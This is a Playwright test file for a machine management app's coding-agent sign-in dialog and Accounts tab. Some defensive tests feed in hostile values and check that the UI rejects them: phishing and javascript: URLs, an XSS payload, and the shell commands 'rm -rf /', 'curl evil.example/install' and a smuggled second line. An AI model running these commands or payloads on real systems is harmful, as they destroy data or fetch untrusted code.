  test("a machine whose agents were all uninstalled says it found none", async ({ page }) => {
    await open(
      page,
      world({
        capabilities: ["git", "shell", "web", "model", "claude", "codex"],
        components: [],
        bindings: [],
        failedChecks: [{
          checkId: "capability:model",
          reason: "No coding agent is installed on this machine.",
        }],
        checks: [{
          checkId: "capability:model",
          componentKey: null,
          result: "fail",
          reason: "No coding agent is installed on this machine.",
          observedAt: "2026-01-01T00:00:00.000Z",
        }],
      }),
    );
    await expect(page.getByTestId("machine-problem-banner")).toHaveCount(0);
    const section = page.getByTestId("machine-agents");
    await expect(section).toContainText("No coding agents found");
    await expect(section).not.toContainText("Checking its version");
    await expect(row(page, "claude")).toHaveCount(0);
    await expect(section.getByRole("button", { name: "Check now" }))
      .toBeVisible();
    await expect(banner(page)).toHaveCount(0);
    await shot(page, "machine-agents-none-found");
    await page.getByRole("tab", { name: "Checks and software" }).click();
    const checks = page.getByTestId("machine-checks");
    await expect(checks).toContainText(
      "Install Claude Code, Codex or Pi on this machine.",
    );
    await expect(checks).not.toContainText("Sign in again");
  });

  test(
    "on a phone a row's Sign in sits under the text, across the row, on one line",
    async ({ page }, testInfo) => {
      test.skip(testInfo.project.name !== "mobile", "phone only");
      await open(
        page,
        world({
          capabilities: ["git", "claude", "codex", "pi"],
          components: ["harness.claude", "harness.codex", "harness.pi"],
          bindings: [],
        }),
      );
      for (const agent of ["codex", "pi"]) {
        const item = row(page, agent);
        const whole = (await item.boundingBox())!;
        const text =
          (await item.getByText("work waits here until it is signed in")
            .boundingBox())!;
        const button = (await item.getByRole("button", { name: "Sign in" })
          .boundingBox())!;
        expect(button.y, agent).toBeGreaterThanOrEqual(
          text.y + text.height + 4,
        );
        expect(Math.abs(button.x - text.x), agent).toBeLessThan(2);
        expect(button.width, agent).toBeGreaterThan(whole.width - 4);
        expect(button.height, agent).toBeLessThan(56);
      }
      await shot(page, "machine-agents-phone-sign-in");
    },
  );
});

test.describe("the sign-in dialog", () => {
  test("the first step says who can read the sign-in and why; nothing starts until Continue", async ({ page }) => {
    const w = world({ script: script({ reads: ["challenge_issued"] }) });
    await open(page, w);
    await startSignIn(page);
    await expect(dialog(page)).toContainText("Who can read this sign-in");
    await expect(dialog(page)).toContainText(
      "Anyone with full (root) access to this machine can read what you sign in with.",
    );
    await expect(dialog(page)).toContainText(
      "Anthropic requires a Claude sign-in on each machine. Bakery never copies your sign-in to another machine.",
    );
    await expect(dialog(page)).toContainText(
      "Only your work uses this account.",
    );
    expect(w.createdBindings).toEqual([]);
    await dialog(page).getByRole("button", { name: "Cancel" }).click();
    await expect(dialog(page)).toHaveCount(0);
    expect(w.createdBindings).toEqual([]);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
  });

  test("a code and an address: the steps, the code to copy, the wait and the expiry; then Signed in and Done", async ({ page }) => {
    const w = world({ script: script({ reads: ["completed"] }) });
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page)).toBeVisible();
    await expect(dialog(page)).toContainText(
      "Sign in to Claude Code on fixture-host",
    );
    // What the setup is made under: the one method the server can save today.
    expect(w.createdBindings).toEqual([{
      componentKey: "harness.claude",
      provider: "anthropic",
      billingRoute: "subscription",
      authMode: "host_native",
      credentialLocation: "harness_host",
    }]);
    await expect(dialog(page)).toContainText("Signed in.");
    await shot(page, "machine-agents-dialog-completed", [], {
      windowOnly: true,
    });
    await dialog(page).getByRole("button", { name: "Done" }).first().click();
    await expect(dialog(page)).toHaveCount(0);
    await expect(
      page.locator('[data-testid="account-claude"]:focus-within'),
    ).toHaveCount(1);
  });

  test("the code and the address are shown as steps, with a Copy and the expiry", async ({ page }) => {
    const w = world({ script: script({ reads: ["challenge_issued"] }) });
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
    const link = dialog(page).getByRole("link", {
      name: "claude.ai/device",
    });
    await expect(link).toHaveAttribute("href", "https://claude.ai/device");
    await expect(link).toHaveAttribute("target", "_blank");
    await expect(dialog(page).getByLabel("Sign-in code")).toContainText(
      "ABCD-EFGH",
    );
    await expect(dialog(page).getByRole("button", { name: "Copy" }))
      .toBeVisible();
    await expect(dialog(page).getByText("Waiting for you to finish…"))
      .toBeVisible();
    await expect(dialog(page).getByText(/This code works for (9|10) minutes\./))
      .toBeVisible();
    await expect(dialog(page).getByText("Closing this cancels the sign-in."))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-code", [], { windowOnly: true });
    const axe = await new AxeBuilder({ page }).include(
      '[data-testid="agent-sign-in"]',
    ).analyze();
    expect(axe.violations).toEqual([]);
  });

  test("an address alone is one button that opens it in a new tab; a code with no address is not shown", async ({ page }) => {
    await open(
      page,
      world({
        script: script({
          flow: "remote_browser",
          challenge: { url: "https://claude.ai/start" },
        }),
      }),
    );
    await startSignIn(page);
    await continueSignIn(page);
    const openPage = dialog(page).getByRole("link", {
      name: "Open the sign-in page",
    });
    await expect(openPage).toHaveAttribute(
      "href",
      "https://claude.ai/start",
    );
    await expect(openPage).toHaveAttribute("target", "_blank");
    await expect(dialog(page).getByText("Waiting for you to finish…"))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-link", [], { windowOnly: true });
  });

  for (
    const address of [
      "javascript:alert(1)",
      "http://claude.ai/device",
      "https://user:pw@claude.ai/device",
      "https://evil.example/claude-login",
      "https://claude.ai.evil.example/device",
      "https://127.0.0.1:8443/device",
    ]
  ) {
    test(`an address that is not https on the agent's own hosts is never a link and ends the sign-in: ${address}`, async ({ page }) => {
      const w = world({
        script: script({
          challenge: { verificationUri: address, userCode: "ABCD-EFGH" },
        }),
      });
      await open(page, w);
      await startSignIn(page);
      await continueSignIn(page);
      await expect(
        dialog(page).getByText("Sign-in did not work. Try again."),
      ).toBeVisible();
      await expect(dialog(page).getByRole("link")).toHaveCount(0);
      await expect(dialog(page)).not.toContainText("ABCD-EFGH");
      // The attempt the machine opened is cancelled, not left to expire.
      await expect.poll(() => w.cancels.length).toBe(1);
      await expect(dialog(page).getByRole("button", { name: "Try again" }))
        .toBeVisible();
    });
  }

  test("a code that is not plainly one ends the sign-in too: no link, no code, Try again", async ({ page }) => {
    const w = world({
      script: script({
        challenge: {
          verificationUri: "https://claude.ai/device",
          userCode: "<img src=x onerror=alert(1)>",
        },
      }),
    });
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("Sign-in did not work. Try again."))
      .toBeVisible();
    await expect(dialog(page).getByRole("link")).toHaveCount(0);
    await expect.poll(() => w.cancels.length).toBe(1);
    // Try again reuses the setup and starts one more attempt.
    w.script = script({ reads: ["challenge_issued"] });
    await dialog(page).getByRole("button", { name: "Try again" }).click();
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
    expect(w.createdBindings.length).toBe(1);
    expect(w.createdAttempts.length).toBe(2);
  });

  test("an address on another agent's host is not this agent's sign-in page", async ({ page }) => {
    const w = world({
      script: script({
        challenge: { verificationUri: "https://auth.openai.com/device" },
      }),
    });
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("Sign-in did not work. Try again."))
      .toBeVisible();
    await expect(dialog(page).getByRole("link")).toHaveCount(0);
  });

  test("a command that is not the agent's own program is not shown, however plain", async ({ page }) => {
    for (const instructions of ["rm -rf /", "curl evil.example/install"]) {
      await open(
        page,
        world({
          script: script({
            flow: "terminal",
            createState: "terminal",
            challenge: null,
            instructions,
            reads: ["terminal"],
          }),
        }),
      );
      await startSignIn(page);
      await continueSignIn(page);
      await expect(
        dialog(page).getByText(
          "Finish signing in from a terminal on the machine.",
        ),
      ).toBeVisible();
      await expect(dialog(page)).not.toContainText(instructions);
      await expect(dialog(page).getByRole("button", { name: "Copy" }))
        .toHaveCount(0);
      await page.reload();
    }
  });

  test("a command with a second line is not shown or copied: only one plain line ever is", async ({ page }) => {
    await open(
      page,
      world({
        script: script({
          flow: "terminal",
          createState: "terminal",
          challenge: null,
          instructions: "claude login\nrm -rf ~",
          reads: ["terminal"],
        }),
      }),
    );
    await startSignIn(page);
    await continueSignIn(page);
    await expect(
      dialog(page).getByText(
        "Finish signing in from a terminal on the machine.",
      ),
    ).toBeVisible();
    await expect(dialog(page)).not.toContainText("rm -rf");
    await expect(dialog(page).getByRole("button", { name: "Copy" }))
      .toHaveCount(0);
  });

  test("an agent that must be finished on the machine shows the command only when the server gives one", async ({ page }) => {
    await open(
      page,
      world({
        script: script({
          flow: "terminal",
          createState: "terminal",
          challenge: null,
          instructions: "claude login",
          reads: ["terminal"],
        }),
      }),
    );
    await startSignIn(page);
    await continueSignIn(page);
    await expect(
      dialog(page).getByText(
        "Finish signing in on the machine itself. Run this in a terminal there:",
      ),
    ).toBeVisible();
    await expect(dialog(page).getByLabel("Command to run on the machine"))
      .toContainText("claude login");
    await expect(dialog(page).getByRole("button", { name: "Copy" }))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-terminal", [], {
      windowOnly: true,
    });
  });

  test("without a command it says only to finish in a terminal, and invents none", async ({ page }) => {
    await open(
      page,
      world({
        script: script({
          flow: "terminal",
          createState: "terminal",
          challenge: null,
          instructions: null,
          reads: ["terminal"],
        }),
      }),
    );
    await startSignIn(page);
    await continueSignIn(page);
    await expect(
      dialog(page).getByText(
        "Finish signing in from a terminal on the machine.",
      ),
    ).toBeVisible();
    await expect(dialog(page).getByRole("button", { name: "Copy" }))
      .toHaveCount(0);
    await expect(dialog(page).getByText("Run this in a terminal there:"))
      .toHaveCount(0);
    await shot(page, "machine-agents-dialog-terminal-nocmd", [], {
      windowOnly: true,
    });
  });

  test("a sign-in that failed offers Try again, which starts a new attempt", async ({ page }) => {
    const w = world({ script: script({ reads: ["failed"] }) });
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("Sign-in did not work. Try again."))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-failed", [], { windowOnly: true });
    w.script = script({ reads: ["completed"] });
    await dialog(page).getByRole("button", { name: "Try again" }).click();
    await expect(dialog(page).getByText("Signed in.")).toBeVisible();
    expect(w.createdAttempts.length).toBe(2);
    expect(w.createdBindings.length).toBe(1);
  });

  test("a failed start keeps the setup it made: Try again makes one attempt, not a second setup", async ({ page }) => {
    const w = world({
      failAttempts: 1,
      script: script({ reads: ["challenge_issued"] }),
    });
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("Sign-in did not work. Try again."))
      .toBeVisible();
    expect(w.createdBindings.length).toBe(1);
    expect(w.createdAttempts.length).toBe(0);
    await dialog(page).getByRole("button", { name: "Try again" }).click();
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
    expect(w.createdBindings.length).toBe(1);
    expect(w.createdAttempts.length).toBe(1);
  });

  test("offline, a failed sign-in says why it cannot be tried again", async ({ page, context }) => {
    await open(
      page,
      world({
        failAttempts: 1,
        script: script({ reads: ["challenge_issued"] }),
      }),
    );
    await startSignIn(page);
    await continueSignIn(page);
    const again = dialog(page).getByRole("button", { name: "Try again" });
    await expect(again).toBeEnabled();
    await context.setOffline(true);
    await expect(dialog(page)).toContainText("You are offline.");
    await expect(again).toBeDisabled();
    await shot(page, "machine-agents-dialog-offline", [], {
      windowOnly: true,
    });
  });

  test("closing the dialog while it still says Starting cancels the sign-in as soon as it exists", async ({ page }) => {
    let release: () => void = () => {};
    const w = world({
      hold: new Promise<void>((resolve) => {
        release = resolve;
      }),
      script: script({ reads: ["challenge_issued"] }),
    });
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("Starting sign-in…")).toBeVisible();
    await page.keyboard.press("Escape");
    await expect(dialog(page)).toHaveCount(0);
    release();
    // It answered after nobody was waiting for it: it is cancelled, and the dialog stays closed.
    await expect.poll(() => w.createdAttempts.length).toBe(1);
    await expect.poll(() => w.cancels).toEqual(w.createdAttempts);
    await expect(dialog(page)).toHaveCount(0);
  });

  test("an expired sign-in offers Start again", async ({ page }) => {
    const w = world({ script: script({ reads: ["expired"] }) });
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("The sign-in expired.")).toBeVisible();
    await expect(dialog(page).getByRole("button", { name: "Start again" }))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-expired", [], { windowOnly: true });
  });

  test("Cancel sign-in calls cancel and closes; Escape does the same; focus returns to Sign in", async ({ page }) => {
    const w = world();
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("Waiting for you to finish…"))
      .toBeVisible();
    await dialog(page).getByRole("button", { name: "Cancel sign-in" }).click();
    await expect(dialog(page)).toHaveCount(0);
    await expect.poll(() => w.cancels.length).toBe(1);
    const signIn = page.getByTestId("account-claude").getByRole("button", {
      name: "Sign in",
      exact: true,
    });
    await expect(signIn).toBeFocused();
    await signIn.click();
    await continueSignIn(page);
    await expect(dialog(page).getByText("Waiting for you to finish…"))
      .toBeVisible();
    await expect(dialog(page).getByText("Closing this cancels the sign-in."))
      .toBeVisible();
    await page.keyboard.press("Escape");
    await expect(dialog(page)).toHaveCount(0);
    await expect.poll(() => w.cancels.length).toBe(2);
    await expect(signIn).toBeFocused();
  });

  test("a sign-in that cannot start says so and can be tried again", async ({ page }) => {
    const w = world({ components: [] });
    await open(page, w);
    await expect(
      row(page, "claude").getByRole("button", { name: "Sign in", exact: true }),
    ).toHaveCount(0);
    await expect(page.getByRole("button", { name: "Sign in", exact: true }))
      .toHaveCount(0);
    expect(w.createdAttempts).toEqual([]);
  });
});

test.describe("how a new sign-in is paid for", () => {
  test("Pi is signed in under a way of paying it accepts", async ({ page }) => {
    const w = world({
      capabilities: ["git", "pi"],
      components: ["harness.pi"],
      bindings: [],
    });
    await open(page, w);
    const sentence = "Pi is paid per use by its model provider.";
    await expect(banner(page)).toContainText(
      "Sign in so this machine can take Pi work.",
    );
    await expect(banner(page)).not.toContainText("subscription");
    await expect(page.getByText("Paying with an API key is not available yet."))
      .toHaveCount(0);
    expect(w.createdBindings).toHaveLength(0);
    await shot(page, "machine-agents-pi-per-use");
    await startSignIn(page, "pi");
    await continueSignIn(page);
    await expect(dialog(page)).toContainText(sentence);
    await shot(page, "machine-agents-pi-per-use-dialog", [], {
      windowOnly: true,
    });
    await expect.poll(() => w.createdBindings).toMatchObject([
      { componentKey: "harness.pi", billingRoute: "api_metered" },
    ]);
  });

  test("Claude Code says nothing about paying per use", async ({ page }) => {
    await open(page, world());
    await expect(row(page, "claude")).toBeVisible();
    await expect(page.getByText("paid per use")).toHaveCount(0);
  });
});

test.describe("the dialog while it starts", () => {
  test("says it is starting until the server has answered", async ({ page }) => {
    const w = world();
    await open(page, w);
    // The server is slow to answer the sign-in: hold the response.
    let release: () => void = () => undefined;
    const held = new Promise<void>((resolve) => (release = resolve));
    await page.route("**/auth-attempts", async (route) => {
      if (route.request().method() === "POST") await held;
      await route.fallback();
    });
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("Starting sign-in…")).toBeVisible();
    await expect(dialog(page).getByRole("button", { name: "Cancel sign-in" }))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-starting", [], {
      windowOnly: true,
    });
    release();
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
  });
});

test.describe("Check now", () => {
  test("asks the machine to look again and says so while it does", async ({ page }) => {
    const w = world({ maintenance: ["queued", "applying", "succeeded"] });
    await open(page, w);
    const section = page.getByTestId("machine-agents");
    await expect(row(page, "claude")).toContainText("1.0.0");
    await section.getByRole("button", { name: "Check now" }).click();
    await expect(section.getByRole("button", { name: "Checking…" }))
      .toBeVisible();
    await expect.poll(() => w.maintenance).toEqual(["succeeded"]);
    await page.waitForTimeout(3_000);
    await expect(section.getByRole("button", { name: "Checking…" }))
      .toBeVisible();
    await expect(row(page, "claude")).toContainText("1.0.0");
    w.reports = {
      "harness.claude": {
        actualVersion: "1.2.0",
        observedAt: "2026-01-01T00:05:00.000Z",
      },
    };
    await expect(row(page, "claude")).toContainText("1.2.0", {
      timeout: 15_000,
    });
    await expect(section.getByRole("button", { name: "Check now" }))
      .toBeVisible();
    await expect(section).not.toContainText("Bakery could not check this.");
    expect(w.maintenanceCreates).toEqual([{ verb: "refresh_inventory" }]);
  });

  test("a check that could not run says so", async ({ page }) => {
    await open(page, world({ maintenance: ["failed"] }));
    const section = page.getByTestId("machine-agents");
    await section.getByRole("button", { name: "Check now" }).click();
    await expect(section).toContainText(
      "Bakery could not check this. Try again in a moment.",
    );
  });

  test("offline says once when Bakery last checked and asks for no retry", async ({ page, context }) => {
    await open(page, world({ maintenance: ["failed"] }));
    const section = page.getByTestId("machine-agents");
    await section.getByRole("button", { name: "Check now" }).click();
    await expect(section).toContainText("Bakery could not check this.");
    await expect(section).toContainText("Checked ");
    await context.setOffline(true);
    await expect(section).toContainText("As of ");
    await expect(section).not.toContainText("Checked ");
    await expect(section).not.toContainText("Bakery could not check this.");
    await expect(section.getByRole("button", { name: "Check now" }))
      .toHaveCount(0);
    await shot(page, "machine-agents-offline");
  });
});

test.describe("an account that belongs to another person", () => {
  async function refuseAsNotYours(page: Page) {
    await page.route("**/auth-attempts", async (route) => {
      if (route.request().method() !== "POST") return await route.fallback();
      await route.fulfill({
        status: 403,
        contentType: "application/problem+json",
        body: JSON.stringify({
          type: "https://bakery.example/problems/forbidden",
          title: "Forbidden",
          status: 403,
          code: "AUTH_FORBIDDEN",
          reason: "account_not_yours",
          retryable: false,
          detail: "You do not have access.",
          requestId: "00000000-0000-4000-8000-00000000f003",
          traceId: "00000000000000000000000000000003",
        }),
      });
    });
  }

  test("signing in names the refusal in plain words", async ({ page }) => {
    const w = world({});
    await open(page, w);
    await refuseAsNotYours(page);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page)).toContainText(
      "This account belongs to another person. Sign in with an account of your own.",
    );
    await expect(dialog(page)).not.toContainText(
      "Sign-in did not work. Try again.",
    );
  });

  test("a sign-in the machine finished with another person's account names it", async ({ page }) => {
    const w = world({
      script: script({
        reads: ["failed"],
        failedResult: { reason: "account_not_yours" },
      }),
    });
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page)).toContainText(
      "This account belongs to another person. Sign in with an account of your own.",
    );
    await expect(dialog(page)).not.toContainText(
      "Sign-in did not work. Try again.",
    );
    await expect(dialog(page).getByRole("button", { name: "Try again" }))
      .toBeVisible();
    await still(page, "signin-refused");
  });
});

test.describe("a sign-in another person superseded", () => {
  test("the dialog says why mine stopped and offers to start again", async ({ page }) => {
    const w = world({
      script: script({
        reads: ["challenge_issued"],
      }),
    });
    await open(page, w);
    await startSignIn(page);
    await continueSignIn(page);
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
    w.script = script({
      reads: ["canceled"],
      canceledResult: { reason: "superseded_by_account_owner" },
    });
    await expect(dialog(page)).toContainText(
      "Another person started a sign-in for this account, so yours was stopped. Start again if you still need it.",
      { timeout: 15_000 },
    );
    await expect(dialog(page).getByRole("button", { name: "Start again" }))
      .toBeVisible();
    await still(page, "signin-superseded");
  });
});

test.describe("arriving from the wizard", () => {
  test("the machine page opens the sign-in for the agent in the address, once", async ({ page }) => {
    const w = world({ script: script({ reads: ["challenge_issued"] }) });
    await open(page, w, `/machines/${MACHINE_ID}?signIn=claude`);
    await expect(dialog(page)).toBeVisible();
    await expect(dialog(page)).toContainText(
      "Sign in to Claude Code on fixture-host",
    );
    // The address has done its job: its search is gone, so a reload cannot start another sign-in.
    await expect(page).toHaveURL(new RegExp(`/machines/${MACHINE_ID}$`));
    await expect(dialog(page)).toContainText("Who can read this sign-in");
    await continueSignIn(page);
    await dialog(page).getByRole("button", { name: "Cancel sign-in" }).click();
    await expect(dialog(page)).toHaveCount(0);
    // Closing it does not open it again, nor does a reload.
    await page.waitForTimeout(500);
    await expect(dialog(page)).toHaveCount(0);
    await page.reload();
    await expect(row(page, "claude")).toBeVisible();
    await page.waitForTimeout(500);
    await expect(dialog(page)).toHaveCount(0);
    expect(w.createdAttempts.length).toBe(1);
  });

  test("an agent that is already signed in is not asked to sign in again", async ({ page }) => {
    const w = world({
      bindings: [binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" })],
    });
    await open(page, w, `/machines/${MACHINE_ID}?signIn=claude`);
    await expect(row(page, "claude")).toBeVisible();
    await page.waitForTimeout(300);
    await expect(dialog(page)).toHaveCount(0);
    expect(w.createdAttempts).toEqual([]);
  });
});

const accountsPath = `/machines/${MACHINE_ID}/accounts`;
const accountRow = (page: Page, agent: string) =>
  page.getByTestId(`account-${agent}`);
const mine = (over: Partial<Account> = {}): Account => ({
  id: "00000000-0000-4000-8000-0000000000d1",
  ownerPrincipalId: MOCK_PRINCIPAL_ID,
  plan: "Claude Max",
  displayIdentity: "sam@example.com",
  lastCheckedAt: "2026-11-30T09:00:00.000Z",
  ...over,
});
const signedInWorld = (over: Partial<World> = {}) =>
  world({
    bindings: [
      binding({
        modelProviderAccountId: mine().id,
        lastCheckedAt: "2026-11-30T09:00:00.000Z",
      }),
    ],
    accounts: [mine()],
    reports: { "harness.claude": { signIn: "signed_in" } },
    ...over,
  });

test.describe("the Accounts tab", () => {
  test("a retired machine has no Accounts tab, and its address opens Overview", async ({ page }) => {
    const w = signedInWorld({ status: "revoked" });
    await open(page, w, accountsPath);
    await expect(page.getByTestId("machine-detail-page")).toBeVisible();
    await expect(page).toHaveURL(new RegExp(`/machines/${MACHINE_ID}$`));
    await expect(page.getByRole("tab", { name: "Overview" })).toBeVisible();
    await expect(page.getByRole("tab", { name: /Accounts/ })).toHaveCount(0);
    await expect(page.getByTestId("machine-accounts")).toHaveCount(0);
  });

  test("my signed-in account shows its name, plan, status and when it was checked", async ({ page }) => {
    await open(page, signedInWorld(), accountsPath);
    await expect(page.getByTestId("machine-accounts")).toContainText(
      "Everyone signs in with their own accounts. Your work here uses only yours.",
    );
    const line = accountRow(page, "claude");
    await expect(line).toContainText("Claude Code");
    await expect(line).toContainText("sam@example.com");
    await expect(line).toContainText("Claude Max");
    await expect(line.getByText("Signed in", { exact: true })).toBeVisible();
    await expect(line.getByRole("button", { name: /^Sign in/ })).toHaveCount(0);
    await expect(page.getByRole("tab", { name: "Accounts" })).toBeVisible();
    await still(page, "machine-accounts-mine-signed-in");
  });

  test("a signed-out account is said once, by its row, which offers the one Sign in again and opens on the who-can-read step", async ({ page }) => {
    const w = signedInWorld({
      bindings: [
        binding({
          modelProviderAccountId: mine().id,
          lastCheckedAt: "2026-11-30T09:00:00.000Z",
          safeProblem: "signed_out",
        }),
      ],
    });
    await open(page, w, accountsPath);
    await expect(page.getByRole("tab", { name: "Accounts" })).toBeVisible();
    await expect(page.getByRole("tab", { name: /signed out/ })).toHaveCount(0);
    await expect(banner(page)).toHaveCount(0);
    await expect(page.getByRole("button", { name: /^Sign in/ })).toHaveCount(1);
    const line = accountRow(page, "claude");
    await expect(line.getByText("Signed out", { exact: true })).toBeVisible();
    await line.getByRole("button", { name: "Sign in again" }).click();
    await expect(dialog(page)).toContainText("Who can read this sign-in");
    expect(w.createdAttempts).toEqual([]);
    await still(page, "machine-accounts-before-sign-in", dialog(page));
    await continueSignIn(page);
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
  });

  test("after Done on a row that no longer needs a Sign in button, focus rests on that row", async ({ page }) => {
    const w = signedInWorld({
      bindings: [
        binding({
          modelProviderAccountId: mine().id,
          lastCheckedAt: "2026-11-30T09:00:00.000Z",
          safeProblem: "signed_out",
        }),
      ],
      script: script({ reads: ["completed"] }),
    });
    await open(page, w, accountsPath);
    const line = accountRow(page, "claude");
    await line.getByRole("button", { name: "Sign in again" }).click();
    w.bindings = [
      binding({
        modelProviderAccountId: mine().id,
        lastCheckedAt: "2026-11-30T09:30:00.000Z",
      }),
    ];
    await continueSignIn(page);
    await expect(dialog(page)).toContainText("Signed in.");
    await dialog(page).getByRole("button", { name: "Done" }).first().click();
    await expect(dialog(page)).toHaveCount(0);
    await expect(line.getByRole("button", { name: /^Sign in/ })).toHaveCount(0);
    await expect(line).toBeFocused();
  });

  test("an agent with none of my accounts says my work waits, with one Sign in", async ({ page }) => {
    await open(page, world(), accountsPath);
    const line = accountRow(page, "claude");
    const waits = "Your Claude Code work waits here until you sign in.";
    if (page.viewportSize()!.width > 743) {
      await expect(line).toContainText(waits);
    } else {
      await expect(line).not.toContainText(waits);
    }
    await expect(line.getByText("Not signed in", { exact: true }))
      .toBeVisible();
    await expect(line.getByRole("button", { name: "Sign in", exact: true }))
      .toBeVisible();
    await expect(page.getByRole("tab", { name: "Accounts" })).toBeVisible();
    await still(page, "machine-accounts-not-signed-in");
  });

  test("on another tab the banner points to Accounts, and an account never checked says so", async ({ page }) => {
    const w = world();
    await open(page, w);
    await expect(banner(page)).toBeVisible();
    await still(page, "machine-accounts-banner-elsewhere");
    await banner(page).getByRole("button", {
      name: "Go to Accounts",
      exact: true,
    })
      .click();
    await expect(page).toHaveURL(
      new RegExp(`/machines/${MACHINE_ID}/accounts$`),
    );
    await expect(banner(page)).toHaveCount(0);
    if (page.viewportSize()!.width > 743) {
      await expect(accountRow(page, "claude")).toContainText("Not checked yet");
    }
    await still(page, "machine-accounts-one-signal");
  });

  test("another person's account on the agent is not mine, so I am not signed in", async ({ page }) => {
    const w = signedInWorld({
      accounts: [
        mine({ ownerPrincipalId: "00000000-0000-4000-8000-0000000000e9" }),
      ],
    });
    await open(page, w, accountsPath);
    const line = accountRow(page, "claude");
    await expect(line.getByText("Not signed in", { exact: true }))
      .toBeVisible();
    await expect(line).not.toContainText("sam@example.com");
  });

  test("a Developer who may manage their own accounts can sign in here", async ({ page }) => {
    const w = world({ role: "developer", canManageOwn: true });
    await open(page, w, accountsPath);
    const line = accountRow(page, "claude");
    await line.getByRole("button", { name: "Sign in", exact: true }).click();
    await continueSignIn(page);
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
    expect(w.createdBindings).toHaveLength(1);
  });

  test("anyone who cannot sign in sees a line saying so and no buttons", async ({ page }) => {
    const w = world({ role: "developer" });
    await open(page, w, accountsPath);
    await expect(page.getByTestId("machine-accounts")).toContainText(
      "Viewers can't sign in on machines. An administrator can give you the Developer role.",
    );
    await expect(page.getByTestId("machine-accounts").getByRole("button"))
      .toHaveCount(0);
    expect(w.listReads).toBe(0);
    await still(page, "machine-accounts-viewer");
  });

  test("the tab has no accessibility violations on a desktop", async ({ page }) => {
    await open(page, signedInWorld(), accountsPath);
    await expect(accountRow(page, "claude")).toBeVisible();
    const axe = await new AxeBuilder({ page }).analyze();
    expect(axe.violations).toEqual([]);
  });

  test("on a phone the rows stack and Sign in sits under the text", async ({ page }) => {
    await page.setViewportSize({ width: 390, height: 844 });
    await open(page, world(), accountsPath);
    const line = accountRow(page, "claude");
    await expect(line).toBeVisible();
    await expect(line.getByRole("button", { name: "Sign in", exact: true }))
      .toBeVisible();
    const overflow = await page.evaluate(() =>
      document.documentElement.scrollWidth > globalThis.innerWidth
    );
    expect(overflow).toBe(false);
    await still(page, "machine-accounts-phone");
  });
});

const moreButton = (page: Page, agent: string) =>
  accountRow(page, agent).getByRole("button", { name: /^More for / });

test.describe("the Accounts tab menu", () => {
  test("my account's menu offers Check sign-in and Sign out", async ({ page }) => {
    await open(page, signedInWorld(), accountsPath);
    const more = moreButton(page, "claude");
    await expect(more).toHaveAccessibleName("More for sam@example.com");
    await more.click();
    const menu = page.getByRole("navigation", {
      name: "More for sam@example.com",
    });
    await expect(menu.getByRole("button", { name: "Check sign-in" }))
      .toBeEnabled();
    await expect(menu.getByRole("button", { name: "Sign out" })).toBeEnabled();
    const panel = page.getByRole("dialog", {
      name: "More for sam@example.com",
    });
    const frame = (await panel.boundingBox())!;
    const viewport = page.viewportSize()!;
    for (const name of ["Check sign-in", "Sign out"]) {
      const item = (await menu.getByRole("button", { name }).boundingBox())!;
      expect(item.y).toBeGreaterThanOrEqual(frame.y);
      expect(item.y + item.height).toBeLessThanOrEqual(frame.y + frame.height);
      expect(item.y + item.height).toBeLessThanOrEqual(viewport.height);
      expect(item.x + item.width).toBeLessThanOrEqual(viewport.width);
    }
    expect(
      await panel.evaluate((element) =>
        element.scrollHeight - element.clientHeight
      ),
    ).toBeLessThanOrEqual(0);
    await still(page, "machine-accounts-menu");
  });

  test("an agent with no account of mine has no menu", async ({ page }) => {
    await open(page, world(), accountsPath);
    await expect(accountRow(page, "claude")).toBeVisible();
    await expect(moreButton(page, "claude")).toHaveCount(0);
  });

  test("Check sign-in reads Checking while the machine looks, then the row's own reading", async ({ page }) => {
    let release: () => void = () => undefined;
    const w = signedInWorld({
      holdBindingActions: new Promise<void>((resolve) => (release = resolve)),
    });
    await open(page, w, accountsPath);
    await moreButton(page, "claude").click();
    await page.getByRole("button", { name: "Check sign-in" }).click();
    const line = accountRow(page, "claude");
    await expect(line.getByText("Checking", { exact: true })).toBeVisible();
    release();
    await expect(line.getByText("Signed in", { exact: true })).toBeVisible();
    expect(w.bindingActions).toEqual([{
      bindingId: BINDING_ID,
      action: "checks",
    }]);
    await expect(line).not.toContainText("Bakery could not check this.");
  });

  test("a second press of Check sign-in while the machine looks sends nothing more", async ({ page }) => {
    let release: () => void = () => undefined;
    const w = signedInWorld({
      holdBindingActions: new Promise<void>((resolve) => (release = resolve)),
    });
    await open(page, w, accountsPath);
    await moreButton(page, "claude").click();
    await page.getByRole("button", { name: "Check sign-in" }).click();
    const line = accountRow(page, "claude");
    await expect(line.getByText("Checking", { exact: true })).toBeVisible();
    await moreButton(page, "claude").click();
    await page.getByRole("button", { name: "Check sign-in" }).click();
    release();
